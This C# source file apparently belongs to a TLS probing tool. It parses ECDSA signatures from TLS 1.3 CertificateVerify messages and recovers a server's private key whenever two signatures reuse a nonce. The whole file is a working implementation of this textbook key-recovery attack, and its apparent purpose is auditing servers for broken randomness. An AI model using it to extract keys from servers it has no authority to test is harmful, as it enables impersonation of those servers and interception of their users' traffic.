using System;
using System.Formats.Asn1;
using System.Numerics;
using System.Security.Cryptography;
using System.Text;

namespace probe.Core
{
    /// <summary>An ECDSA signature parsed from a TLS 1.3 CertificateVerify message.</summary>
    public sealed class EcdsaSignature
    {
        /// <summary>The TLS signature scheme (e.g. 0x0403 = ecdsa_secp256r1_sha256).</summary>
        public ushort Algorithm { get; init; }
        /// <summary>The signature r value (big-endian).</summary>
        public byte[] R { get; init; } = Array.Empty<byte>();
        /// <summary>The signature s value (big-endian).</summary>
        public byte[] S { get; init; } = Array.Empty<byte>();
        /// <summary>The message hash z that was signed (Hash over the RFC 8446 4.4.3 padded content).</summary>
        public byte[] MessageHash { get; init; } = Array.Empty<byte>();
    }

    /// <summary>
    /// Parses the ECDSA (r, s) from a TLS 1.3 server CertificateVerify message and computes the
    /// signed message hash z (RFC 8446 section 4.4.3). This is the input needed to detect ECDSA
    /// nonce reuse (duplicate r) and recover the server private key.
    /// </summary>
    public static class EcdsaSignatureParser
    {
        public static EcdsaSignature? ParseServerCertificateVerify(byte[] certificateVerify, byte[] certVerifyTranscriptHash)
        {
            // CertificateVerify: [type 0x0F][length(3)][algorithm(2)][signature_len(2)][signature]
            if (certificateVerify is null || certificateVerify.Length < 8 || certificateVerify[0] != 0x0f)
            {
                return null;
            }

            ushort algorithm = (ushort)((certificateVerify[4] << 8) | certificateVerify[5]);
            int signatureLength = (certificateVerify[6] << 8) | certificateVerify[7];
            if (certificateVerify.Length < 8 + signatureLength)
            {
                return null;
            }

            byte[] signature = certificateVerify.AsSpan(8, signatureLength).ToArray();

            int coordinateLength = GetCoordinateLength(algorithm);
            if (coordinateLength == 0)
            {
                return null;
            }

            // ECDSA signatures are DER-encoded (SEQUENCE { r INTEGER, s INTEGER }) per RFC 8446 4.2.3.
            BigInteger r;
            BigInteger s;
            try
            {
                var reader = new AsnReader(signature, AsnEncodingRules.DER);
                AsnReader sequence = reader.ReadSequence();
                r = sequence.ReadInteger();
                s = sequence.ReadInteger();
            }
            catch (Exception)
            {
                return null;
            }

            // Reject r = 0 or s = 0 (CVE-2022-21449: such signatures are trivially forgeable).
            if (r.IsZero || s.IsZero)
            {
                return null;
            }

            HashAlgorithmName hash = GetHash(algorithm);
            byte[] messageHash = ComputeMessageHash("TLS 1.3, server CertificateVerify", certVerifyTranscriptHash, hash);

            return new EcdsaSignature
            {
                Algorithm = algorithm,
                R = ToPaddedBigEndian(r, coordinateLength),
                S = ToPaddedBigEndian(s, coordinateLength),
                MessageHash = messageHash,
            };
        }

        private static byte[] ToPaddedBigEndian(BigInteger value, int length)
        {
            byte[] be = value.ToByteArray(isUnsigned: true, isBigEndian: true);
            byte[] result = new byte[length];
            int offset = length - be.Length;
            if (offset < 0)
            {
                Array.Copy(be, be.Length - length, result, 0, length);
            }
            else
            {
                Array.Copy(be, 0, result, offset, be.Length);
            }

            return result;
        }

        /// <summary>Computes z = Hash(0x20*64 || context || 0x00 || transcriptHash) (RFC 8446 section 4.4.3).</summary>
        public static byte[] ComputeMessageHash(string context, byte[] transcriptHash, HashAlgorithmName hash)
        {
            byte[] contextBytes = Encoding.ASCII.GetBytes(context);
            byte[] content = new byte[64 + contextBytes.Length + 1 + transcriptHash.Length];
            Array.Fill(content, (byte)0x20, 0, 64);
            contextBytes.CopyTo(content, 64);
            content[64 + contextBytes.Length] = 0x00;
            transcriptHash.CopyTo(content, 64 + contextBytes.Length + 1);

            return hash.Name == "SHA384" ? SHA384.HashData(content)
                 : hash.Name == "SHA512" ? SHA512.HashData(content)
                 : SHA256.HashData(content);
        }

        public static BigInteger GetCurveOrder(ushort algorithm)
        {
            // NIST curve subgroup orders (parsed unsigned).
            return algorithm switch
            {
                0x0403 => ParseOrder("FFFFFFFF00000000FFFFFFFFFFFFFFFFBCE6FAADA7179E84F3B9CAC2FC632551"),
                0x0503 => ParseOrder("FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFC7634D81F4372DDF581A0DB248B0A77AECEC196ACCC52973"),
                0x0603 => ParseOrder("01FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFA51868783BF2F966B7FCC0148F709A5D03BB5C9B8899C47AEBB6FB71E91386409"),
                _ => BigInteger.Zero,
            };
        }

        private static BigInteger ParseOrder(string hex)
        {
            return new BigInteger(Convert.FromHexString(hex), isUnsigned: true, isBigEndian: true);
        }

        private static int GetCoordinateLength(ushort algorithm)
        {
            return algorithm switch
            {
                0x0403 => 32, // ecdsa_secp256r1_sha256 (P-256)
                0x0503 => 48, // ecdsa_secp384r1_sha384 (P-384)
                0x0603 => 66, // ecdsa_secp521r1_sha512 (P-521)
                _ => 0,
            };
        }

        private static HashAlgorithmName GetHash(ushort algorithm)
        {
            return algorithm switch
            {
                0x0503 => HashAlgorithmName.SHA384,
                0x0603 => HashAlgorithmName.SHA512,
                _ => HashAlgorithmName.SHA256,
            };
        }
    }

    /// <summary>
    /// Recovers an ECDSA private key from two signatures that reused the same nonce k
    /// (duplicate r). This is the direct (non-lattice) nonce-reuse attack.
    /// </summary>
    public static class EcdsaNonceReuse
    {
        /// <summary>
        /// Recovers the private key from two signatures with identical r. Returns null when the
        /// algorithms differ, r differs, or the inputs do not admit a unique solution.
        /// </summary>
        public static byte[]? RecoverPrivateKey(EcdsaSignature a, EcdsaSignature b)
        {
            if (a.Algorithm != b.Algorithm || !a.R.AsSpan().SequenceEqual(b.R))
            {
                return null;
            }

            BigInteger n = EcdsaSignatureParser.GetCurveOrder(a.Algorithm);
            if (n.IsZero)
            {
                return null;
            }

            BigInteger r = BigEndianToBigInteger(a.R);
            BigInteger s1 = BigEndianToBigInteger(a.S);
            BigInteger s2 = BigEndianToBigInteger(b.S);
            BigInteger z1 = BigEndianToBigInteger(a.MessageHash);
            BigInteger z2 = BigEndianToBigInteger(b.MessageHash);

            BigInteger sDiff = Mod(s1 - s2, n);
            BigInteger zDiff = Mod(z1 - z2, n);
            if (sDiff.IsZero || zDiff.IsZero || r.IsZero)
            {
                return null;
            }

            // k = (z1 - z2) * (s1 - s2)^-1 mod n
            BigInteger k = Mod(zDiff * ModInverse(sDiff, n), n);
            // d = (s1*k - z1) * r^-1 mod n
            BigInteger d = Mod((s1 * k - z1) * ModInverse(r, n), n);

            int length = (int)((n.GetBitLength() + 7) / 8);
            return ToBigEndian(d, length);
        }

        /// <summary>
        /// Scans a set of signatures for a duplicate r (nonce reuse) and recovers the private key
        /// from the first matching pair. Returns null when no reuse is found.
        /// </summary>
        public static byte[]? DetectNonceReuse(IReadOnlyList<EcdsaSignature> signatures)
        {
            for (int i = 0; i < signatures.Count; i++)
            {
                for (int j = i + 1; j < signatures.Count; j++)
                {
                    if (signatures[i].R.AsSpan().SequenceEqual(signatures[j].R))
                    {
                        byte[]? key = RecoverPrivateKey(signatures[i], signatures[j]);
                        if (key is not null)
                        {
                            return key;
                        }
                    }
                }
            }

            return null;
        }

        private static BigInteger BigEndianToBigInteger(byte[] bytes)
        {
            return new BigInteger(bytes, isUnsigned: true, isBigEndian: true);
        }

        private static byte[] ToBigEndian(BigInteger value, int length)
        {
            byte[] be = value.ToByteArray(isUnsigned: true, isBigEndian: true);
            byte[] result = new byte[length];
            int offset = length - be.Length;
            if (offset < 0)
            {
                Array.Copy(be, be.Length - length, result, 0, length);
            }
            else
            {
                Array.Copy(be, 0, result, offset, be.Length);
            }

            return result;
        }

        private static BigInteger Mod(BigInteger value, BigInteger n)
        {
            value %= n;
            return value.Sign < 0 ? value + n : value;
        }

        private static BigInteger ModInverse(BigInteger value, BigInteger n)
        {
            // n is prime, so a^-1 = a^(n-2) mod n (Fermat's little theorem).
            return BigInteger.ModPow(value, n - 2, n);
        }
    }
}
